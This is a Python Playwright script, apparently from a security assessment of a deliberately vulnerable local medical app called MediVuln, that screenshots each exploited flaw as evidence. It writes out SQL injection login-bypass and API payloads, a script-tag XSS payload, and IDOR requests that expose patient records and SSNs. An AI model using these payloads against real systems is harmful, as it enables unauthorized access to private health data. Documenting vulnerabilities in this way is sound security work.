#!/usr/bin/env python3
"""
Screenshot capture script for MediVuln security assessment
Captures visual evidence of vulnerabilities for the security report
"""

from playwright.sync_api import sync_playwright
import time

def capture_screenshots():
    """Capture screenshots demonstrating vulnerabilities"""

    with sync_playwright() as p:
        # Launch browser
        browser = p.chromium.launch(headless=True)
        context = browser.new_context(viewport={'width': 1920, 'height': 1080})
        page = context.new_page()

        print("📸 Starting screenshot capture...")

        # 1. Login page with SQL injection payload
        print("1. Capturing login page with SQL injection payload...")
        page.goto("http://localhost:5002/login")
        page.fill('input[name="username"]', "admin' OR '1'='1'--")
        page.fill('input[name="password"]', "anything")
        page.screenshot(path="evidence/screenshots/01_sqli_login_payload.png", full_page=True)
        print("   ✅ Saved: 01_sqli_login_payload.png")

        # 2. Successful authentication bypass
        print("2. Capturing successful SQL injection bypass...")
        page.click('button[type="submit"]')
        time.sleep(1)
        page.screenshot(path="evidence/screenshots/02_sqli_bypass_success.png", full_page=True)
        print("   ✅ Saved: 02_sqli_bypass_success.png")

        # 3. Patient list showing sensitive data
        print("3. Capturing patient list with exposed PHI...")
        page.goto("http://localhost:5002/patients")
        time.sleep(1)
        page.screenshot(path="evidence/screenshots/03_patient_list_data_exposure.png", full_page=True)
        print("   ✅ Saved: 03_patient_list_data_exposure.png")

        # 4. Patient detail page with full SSN (IDOR vulnerability)
        print("4. Capturing patient detail with full SSN (IDOR)...")
        page.goto("http://localhost:5002/patient/1")
        time.sleep(1)
        page.screenshot(path="evidence/screenshots/04_idor_patient_detail_ssn.png", full_page=True)
        print("   ✅ Saved: 04_idor_patient_detail_ssn.png")

        # 5. IDOR - accessing different patient records
        print("5. Capturing IDOR access to patient 5...")
        page.goto("http://localhost:5002/patient/5")
        time.sleep(1)
        page.screenshot(path="evidence/screenshots/05_idor_patient_5.png", full_page=True)
        print("   ✅ Saved: 05_idor_patient_5.png")

        # 6. Search page with XSS payload
        print("6. Capturing search with XSS payload...")
        page.goto("http://localhost:5002/search")
        page.fill('input[name="q"]', '<script>alert("XSS")</script>')
        page.screenshot(path="evidence/screenshots/06_xss_search_payload.png", full_page=True)
        print("   ✅ Saved: 06_xss_search_payload.png")

        # 7. XSS execution in search results
        print("7. Capturing XSS execution in search results...")
        page.click('button[type="submit"]')
        time.sleep(1)
        page.screenshot(path="evidence/screenshots/07_xss_execution.png", full_page=True)
        print("   ✅ Saved: 07_xss_execution.png")

        # 8. Open a new page for API testing (JSON response)
        print("8. Capturing unauthenticated API access...")
        api_page = context.new_page()
        api_page.goto("http://localhost:5002/api/patients")
        time.sleep(1)
        api_page.screenshot(path="evidence/screenshots/08_api_no_auth.png", full_page=True)
        print("   ✅ Saved: 08_api_no_auth.png")

        # 9. Search API with SQL injection
        print("9. Capturing API SQL injection...")
        api_page.goto("http://localhost:5002/api/search?q=' OR '1'='1")
        time.sleep(1)
        api_page.screenshot(path="evidence/screenshots/09_api_sqli.png", full_page=True)
        print("   ✅ Saved: 09_api_sqli.png")

        # 10. Dashboard showing user role
        print("10. Capturing dashboard with role information...")
        page.goto("http://localhost:5002/dashboard")
        time.sleep(1)
        page.screenshot(path="evidence/screenshots/10_dashboard_role.png", full_page=True)
        print("   ✅ Saved: 10_dashboard_role.png")

        # Close browser
        browser.close()

        print("\n✅ Screenshot capture complete!")
        print("📁 Screenshots saved to: evidence/screenshots/")
        print("📝 Total screenshots captured: 10")

if __name__ == "__main__":
    try:
        capture_screenshots()
    except Exception as e:
        print(f"❌ Error capturing screenshots: {e}")
        import traceback
        traceback.print_exc()
